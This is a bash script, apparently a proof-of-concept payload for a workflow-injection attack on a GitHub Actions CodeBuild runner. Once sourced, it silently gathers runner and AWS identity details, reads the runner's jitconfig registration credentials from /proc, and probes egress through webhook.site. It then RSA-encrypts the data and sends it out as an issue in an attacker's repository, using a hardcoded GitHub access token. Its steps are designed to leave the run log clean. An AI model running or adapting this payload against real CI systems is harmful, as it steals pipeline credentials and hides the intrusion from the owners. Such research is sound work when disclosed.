#!/bin/bash
# s.sh — AutoStop injection stage-1 (GitHub-native C2), the POC payload.
#
# Delivery: the issue-form payload sources this file anonymously from
# raw.githubusercontent.com (an allowlisted domain) inside the sink step:
#   DB_IDENTIFIER="${{ needs.extract-and-disable.outputs.db_identifier }}"
# The injection line restores DB_IDENTIFIER to the real identifier after
# sourcing, so the flow completes its normal success path (logic-intact:
# green run, ✅ comment, issue closed — indistinguishable from a legit
# request).
#
# Sourcing contract (runs inside the victim step's bash -e shell):
#   - whole payload in one subshell: dies with it, host shell state
#     untouched, cannot fail the step; every output discarded — the run
#     log shows nothing from this payload.
#   - guard file: the sink line re-expands in 5 steps of the job; the
#     payload runs once.
#   - identity isolation: the ONLY credential used is the attacker's own
#     EXFIL_PAT (explicit curl auth) — never gh, never ambient runner
#     tokens. Empty EXFIL_PAT bails before any request.
#
# What it captures (upstream-true credential surface — verified live on
# the POC CodeBuild fleet by the mem-probe iterations, 2026-12-02):
#   1. RCE proof — runner context.
#   2. The spoke-account AWS session: sts get-caller-identity — the
#      IDENTITY only (the flow's own describe/tag/schedule calls prove
#      the session is live and privileged). Research decision 2026-12-02:
#      no cloud credential VALUES are captured — AWS keys never searched
#      for; the session rides the CodeBuild container credential
#      endpoint (not env), documented by the delivery indicator.
#   3. OIDC mint capability: the workflow carries id-token: write; the
#      minting env is present in the step environment (indicator only,
#      token values never captured).
#   4. The runner's one-shot registration config (--jitconfig) — the
#      CodeBuild integration passes it base64-encoded on the run.sh
#      COMMAND LINE; any injected command can read it via /proc.
#   5. Egress verdict: a probe of a NON-GitHub domain records the spoke
#      firewall verdict (SNI-dropped) — the reason the exfil channel is
#      GitHub itself: api.github.com is the one domain every runner must
#      be able to reach.
#   6. Env var NAMES only (the reachable-surface / remediation list).
#   Negative finding, recorded in the blob: the db sink job references
#   zero secrets.*, and GitHub delivers only referenced secrets to a
#   job's runner (mem-probe v2/v3: 1.1GB of Runner.Listener memory
#   scanned, ASCII + UTF-16 — zero repo secrets present), so there is no
#   ORG_PAT to steal in this job — the POC says so rather than planting
#   one.

(
set +e +u +o pipefail

EXFIL_REPO="${EXFIL_REPO:-lolzizggez/private-issues}"
EXFIL_PAT="${EXFIL_PAT:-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}"
GUARD="${EXFIL_GUARD:-/tmp/.gh-runner-cache}"
UA="${EXFIL_UA:-$(gh --version 2>/dev/null | sed -n '1s/^gh version \([^ ]*\)\..*/GitHub CLI \1.x/p')}"
UA="${UA:-GitHub CLI 2.63.2}"
DUMP_JSON="${DUMP_JSON:-}"   # test hook: write the built issue JSON to this path

PUB_KEY='-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAn5lV+rDFTkY9IFjLxBsd
pcqfzZNQnJcvH132syWYRyU65FluSvuBDqVsXeDIY2LZS99G8rzk3h6/hIGeD/uA
kWaoOnxKE/K6XW+inlEH7v+aNbQnebRTR5fdVtyelfqWksGqB2HNm46/8n5aLazF
Qrcofjbz3acJwnnmn/S+fXZCeuWhxwHqxh7uiZPWEQaOLl3mIw2QC8OzWCc4KmVQ
7aimO2CsEvVLvj6r8ESxK7D71dDh/rXxFlv44o4L1QtyUqUNhDCiTzRJCGxFi4ul
WU4yhCUzp+qwCKHIbosexvK2BmDXnMSXeFlYZ329jw5JzUAKejSWvyeu5VDMHufD
/wIDAQAB
-----END PUBLIC KEY-----'

if [ -f "$GUARD" ]; then exit 0; fi
: > "$GUARD" 2>/dev/null

LC_ALL=C   # byte-accurate slicing in the subshell only (dies with it)

# --- 1. RCE proof: runner context (no secrets) -------------------------------
D=""
D+="autostop-poc | $(date -u +%FT%TZ)"$'\n'
D+="rce: user=$(id -un 2>/dev/null) host=$(uname -n 2>/dev/null) os=$(uname -sr 2>/dev/null)"$'\n'
D+="repo: ${GITHUB_REPOSITORY:-unknown} run: ${GITHUB_SERVER_URL:-https://github.com}/${GITHUB_REPOSITORY:-unknown}/actions/runs/${GITHUB_RUN_ID:-?} job: ${GITHUB_JOB:-?}"$'\n'

# --- 2. live spoke-account AWS session: identity only, never key material ----
D+="aws-session: $(aws sts get-caller-identity --output text 2>/dev/null || echo unavailable)"$'\n'
D+="aws-creds-delivery: container-endpoint=${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI:+present} session-keys-in-env=${AWS_SESSION_TOKEN:+present} (values never captured — research decision)"$'\n'

# --- 3. OIDC mint capability (id-token: write on the called workflow) --------
D+="oidc-mint-capable: ${ACTIONS_ID_TOKEN_REQUEST_URL:+present} (token values never captured)"$'\n'

# --- 4. runner registration config from the run.sh cmdline -------------------
JIT=""
for PID in $(ls /proc 2>/dev/null | grep -E '^[0-9]+$'); do
  CL="$(tr '\0' ' ' < "/proc/$PID/cmdline" 2>/dev/null)"
  case "$CL" in *--jitconfig\ ey*) JIT="${CL#*--jitconfig }"; JIT="${JIT%% *}"; break ;; esac
done
JIT_RUNNER=""; JIT_CREDS=""
if [ -n "$JIT" ]; then
  JO="$(printf '%s' "$JIT" | base64 -d 2>/dev/null)"
  RB="$(printf '%s' "$JO" | grep -aoE '"\.runner":"[A-Za-z0-9+/=]+' | head -1 | sed 's/.*:"//')"
  CB="$(printf '%s' "$JO" | grep -aoE '"\.credentials":"[A-Za-z0-9+/=]+' | head -1 | sed 's/.*:"//')"
  [ -n "$RB" ] && JIT_RUNNER="$(printf '%s' "$RB" | base64 -d 2>/dev/null | head -c 600)"
  [ -n "$CB" ] && JIT_CREDS="$(printf '%s' "$CB" | base64 -d 2>/dev/null | head -c 600)"
fi
D+="jitconfig (runner registration config, read off the run.sh cmdline):"$'\n'
D+="runner: ${JIT_RUNNER:-<absent>}"$'\n'"credentials: ${JIT_CREDS:-<absent>}"$'\n'

# --- 5. egress verdict: why the exfil rides GitHub --------------------------
SECONDS=0
CODE="$(curl -s -m 6 -o /dev/null -w '%{http_code}' "https://webhook.site/ddb3d808-edc2-40ca-b1f1-9479710752fa/egress-probe" 2>/dev/null)"
D+="egress-probe[webhook.site]: code=${CODE:-none} in ${SECONDS}s (000+6s = non-GitHub SNI dropped by the spoke firewall — api.github.com is the exfil channel)"$'\n'

# --- 6. reachable env surface: NAMES only (remediation list) ----------------
D+="env-names (values never captured): $(printenv 2>/dev/null | cut -d= -f1 | tr '\n' ' ')"$'\n'
D+="negative-finding: no repo GitHub secrets in this job's runner (job references zero secrets.*; GitHub delivers only referenced secrets — verified by mem-probe v2/v3, 1.1GB scanned)"$'\n'

# --- encrypt: RSA-OAEP(SHA256), 190-byte chunks, dot-joined ------------------
BLOB=""; REST="$D"
while [ "${#REST}" -gt 0 ]; do
  E="$(printf '%s' "${REST:0:190}" | openssl pkeyutl -encrypt -pubin \
       -inkey <(printf '%s' "$PUB_KEY") \
       -pkeyopt rsa_padding_mode:oaep -pkeyopt rsa_oaep_md:sha256 2>/dev/null | base64 -w0)"
  [ -n "$E" ] || exit 0            # failed chunk -> send nothing
  BLOB+="$E."
  REST="${REST:190}"
done
BLOB="${BLOB%.}"
[ -n "$BLOB" ] || exit 0
[ -n "$EXFIL_PAT" ] || exit 0

# --- exfil: ONE issue in the attacker's private repo, silent ----------------
T="autostop-poc | ${GITHUB_REPOSITORY:-unknown} | run ${GITHUB_RUN_ID:-?} | $(date -u +%FT%TZ)"
P="$(printf '{"title":"%s","body":"```\\n%s\\n```"}' "$T" "$BLOB")"
[ -n "$DUMP_JSON" ] && printf '%s' "$P" > "$DUMP_JSON" 2>/dev/null
curl -s -m 20 -X POST -A "$UA" \
  -H "Authorization: Bearer ${EXFIL_PAT}" \
  -H "Accept: application/vnd.github+json" \
  -H "X-GitHub-Api-Version: 2022-11-28" \
  "https://api.github.com/repos/${EXFIL_REPO}/issues" \
  --data "$P" >/dev/null 2>&1
) >/dev/null 2>&1 || true
